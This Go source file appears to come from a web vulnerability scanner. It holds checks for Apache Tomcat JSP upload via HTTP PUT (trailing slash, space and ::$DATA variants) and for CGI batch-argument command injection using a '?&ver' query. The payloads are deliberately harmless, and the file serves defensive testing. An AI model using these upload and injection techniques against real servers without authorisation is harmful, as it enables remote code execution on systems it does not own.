package apps

import (
	"context"
	"crypto/sha256"
	"encoding/hex"
	"net/http"
	"net/url"
	"regexp"
	"slices"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/htmlx"
	"github.com/adcaudill/yawast2/internal/inject"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() {
	engine.Register(TomcatPUT{})
	engine.Register(TomcatCGI{})
}

const (
	ruleTomcatPUT = "app.tomcat.put-rce"
	ruleTomcatCGI = "app.tomcat.cgi-rce"
)

// putVariants are the ways to make Tomcat's DefaultServlet (readonly=false)
// write a .jsp it would otherwise refuse: a trailing slash (CVE-2017-12617,
// any OS), and on Windows a trailing space or an NTFS stream name
// (CVE-2017-12615).
var putVariants = []struct{ name, suffix string }{
	{"trailing slash (CVE-2017-12617)", "/"},
	{"trailing space (CVE-2017-12615)", " "},
	{"NTFS ::$DATA stream (CVE-2017-12615)", "::$DATA"},
}

// TomcatPUT checks Tomcat for JSP upload through HTTP PUT (CVE-2017-12615,
// CVE-2017-12617). It uploads a JSP that prints a random marker reversed,
// then requests it: the reversed marker appears only if the JSP ran, so the
// result is conclusive. The file is left in place as evidence; its name is
// fixed per directory, so rescans overwrite it rather than adding files.
// It runs at --level intrusive, only on sites that show Tomcat, in the root
// and up to four application directories, and stops at the first success.
type TomcatPUT struct{}

func (TomcatPUT) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tomcat.put",
		Name: "Tomcat JSP upload (CVE-2017-12615, CVE-2017-12617)",
		Description: "On Tomcat sites, uploads a harmless JSP with PUT (trailing slash, space, and ::$DATA " +
			"variants) and requests it to see whether it runs. Leaves the file as evidence.",
		Phase:    engine.PhaseActive,
		Requires: []engine.Requirement{stack.Needs(stack.Language, "java")},
		// CVE-2017-12617: 7.0.0-7.0.81, 8.0.0.RC1-8.0.46, 8.5.0-8.5.22,
		// 9.0.0.M1-9.0.0 (CVE-2017-12615 is within it); older lines aren't
		// ruled out.
		Affects:       []engine.Affected{{Product: "apache_tomcat", Versions: []string{"<=7.0.81", "8.0 - 8.0.46", "8.5.0 - 8.5.22", "9.0.0"}}},
		Intrusiveness: engine.Intrusive,
		Tags:          []string{"apps", "tomcat", "rce"},
		Rules:         []string{ruleTomcatPUT},
	}
}

func reverse(s string) string {
	r := []rune(s)
	for i, j := 0, len(r)-1; i < j; i, j = i+1, j-1 {
		r[i], r[j] = r[j], r[i]
	}
	return string(r)
}

func (TomcatPUT) Run(ctx context.Context, env *engine.Env) error {
	origin := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host}
	for _, dir := range tomcatContexts(env) {
		sum := sha256.Sum256([]byte(env.Target.Host + dir))
		name := "yawast-" + hex.EncodeToString(sum[:5]) + ".jsp"
		jspURL := origin.ResolveReference(&url.URL{Path: dir + name}).String()
		for _, v := range putVariants {
			if err := ctx.Err(); err != nil {
				return err
			}
			marker := inject.Letters(16)
			jsp := `<% out.print(new StringBuilder("` + marker + `").reverse()); %>`
			putURL := origin.ResolveReference(&url.URL{Path: dir + name + v.suffix}).String()
			req, err := http.NewRequestWithContext(ctx, http.MethodPut, putURL, strings.NewReader(jsp))
			if err != nil {
				return err
			}
			req.Header.Set("Content-Type", "application/octet-stream")
			put, err := env.HTTP.Do(req)
			if err != nil || put.Response.StatusCode < 200 || put.Response.StatusCode >= 300 {
				continue
			}
			got, err := env.HTTP.Get(ctx, jspURL)
			if err != nil || !strings.Contains(string(got.Body), reverse(marker)) {
				// Accepted but not run: the server may have stored the file
				// (as static content, or under the name as sent). It's
				// ours, so it's removed.
				cleanUpPUT(ctx, env, putURL, jspURL)
				continue
			}
			ev := got.Evidence()
			ev.Payload = jsp
			ev.Highlight = reverse(marker)
			ev.Data = map[string]string{"variant": v.name, "uploaded_with": putURL, "file": jspURL,
				"note": "the JSP was left on the server as evidence; it only prints a fixed string"}
			env.Emit(finding.Finding{
				RuleID:     ruleTomcatPUT,
				Confidence: finding.ConfidenceCertain,
				Location:   finding.Location{URL: putURL, Method: http.MethodPut},
				Evidence:   ev,
			})
			return nil
		}
	}
	return nil
}

// cleanUpPUT deletes the file a PUT the server accepted may have stored,
// at the names it may have been stored under, and notes when it may remain.
func cleanUpPUT(ctx context.Context, env *engine.Env, urls ...string) {
	removed := false
	for _, u := range slices.Compact(urls) {
		req, err := http.NewRequestWithContext(ctx, http.MethodDelete, u, nil)
		if err != nil {
			continue
		}
		if ex, err := env.HTTP.Do(req); err == nil && ex.Response.StatusCode >= 200 && ex.Response.StatusCode < 300 {
			removed = true
		}
	}
	if !removed {
		env.Note("the server accepted a PUT of a test file (" + urls[0] + ") that it didn't run as a JSP, and didn't " +
			"accept its deletion; the file, which only prints a fixed string, may remain")
	}
}

// cgiGuesses are script names commonly left in Tomcat CGI directories.
var cgiGuesses = []string{"test.bat", "hello.bat", "printenv.bat", "info.bat", "test.cmd", "hello.cmd"}

var (
	windowsVer = regexp.MustCompile(`Microsoft Windows \[Version \d+\.\d+[\d.]*\]`)
	batchCGI   = regexp.MustCompile(`(?i)/cgi(?:-bin)?/[^?#]*\.(?:bat|cmd)$`)
)

// TomcatCGI checks Tomcat's CGI servlet on Windows for command injection
// through batch file arguments (CVE-2019-0232, enableCmdLineArguments).
// For batch scripts under a cgi-bin path, found by crawling or guessed by
// common name in each Tomcat directory, it requests "script.bat?&ver": the
// "&" ends the script's arguments and runs ver, which only prints the
// Windows version. It runs only on sites that show Tomcat.
type TomcatCGI struct{}

func (TomcatCGI) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.tomcat.cgi",
		Name: "Tomcat CGI command injection (CVE-2019-0232)",
		Description: "On Tomcat sites, requests batch CGI scripts (crawled, or common names under cgi-bin) with " +
			"\"?&ver\" and looks for the output of the Windows ver command.",
		Phase:    engine.PhaseActive,
		Requires: []engine.Requirement{stack.Needs(stack.Language, "java"), stack.Needs(stack.OS, "windows")},
		// CVE-2019-0232: 7.0.0-7.0.93, 8.5.0-8.5.39, 9.0.0.M1-9.0.17, on
		// Windows; 8.0 (end of life) and older lines aren't ruled out.
		Affects:       []engine.Affected{{Product: "apache_tomcat", Versions: []string{"<=7.0.93", "8.0 - 8.5.39", "9.0.0 - 9.0.17"}}},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "tomcat", "rce", "injection"},
		Rules:         []string{ruleTomcatCGI},
	}
}

func (TomcatCGI) Run(ctx context.Context, env *engine.Env) error {
	dirs := tomcatContexts(env)
	if dirs == nil {
		return nil
	}
	origin := &url.URL{Scheme: env.Target.Scheme, Host: env.Target.Host}
	seen := map[string]bool{}
	var scripts []string
	add := func(p string) {
		if !seen[p] {
			seen[p] = true
			scripts = append(scripts, p)
		}
	}
	for _, page := range pages(env) {
		if batchCGI.MatchString(page.Request.URL.Path) {
			add(page.Request.URL.Path)
		}
		if isHTML(page) {
			for _, r := range htmlx.Resources(page.Request.URL, page.Body) {
				if sameOrigin(env.Target, r.URL) && batchCGI.MatchString(r.URL.Path) {
					add(r.URL.Path)
				}
			}
		}
	}
	for _, dir := range dirs {
		for _, name := range cgiGuesses {
			add(dir + "cgi-bin/" + name)
		}
	}

	for _, p := range scripts {
		if err := ctx.Err(); err != nil {
			return err
		}
		u := origin.ResolveReference(&url.URL{Path: p})
		u.RawQuery = "&ver"
		ex, err := env.HTTP.Get(ctx, u.String())
		if err != nil {
			continue
		}
		m := windowsVer.Find(ex.Body)
		if m == nil {
			continue
		}
		// The script must not print a Windows version on its own.
		u.RawQuery = ""
		if base, err := env.HTTP.Get(ctx, u.String()); err != nil || windowsVer.Match(base.Body) {
			continue
		}
		ev := ex.Evidence()
		ev.Payload = "&ver"
		ev.Highlight = string(m)
		ev.Data = map[string]string{"command": "ver", "script": p}
		env.Emit(finding.Finding{
			RuleID:     ruleTomcatCGI,
			Confidence: finding.ConfidenceCertain,
			Location:   finding.Location{URL: ex.Request.URL.String(), Method: http.MethodGet},
			Evidence:   ev,
		})
		return nil
	}
	return nil
}
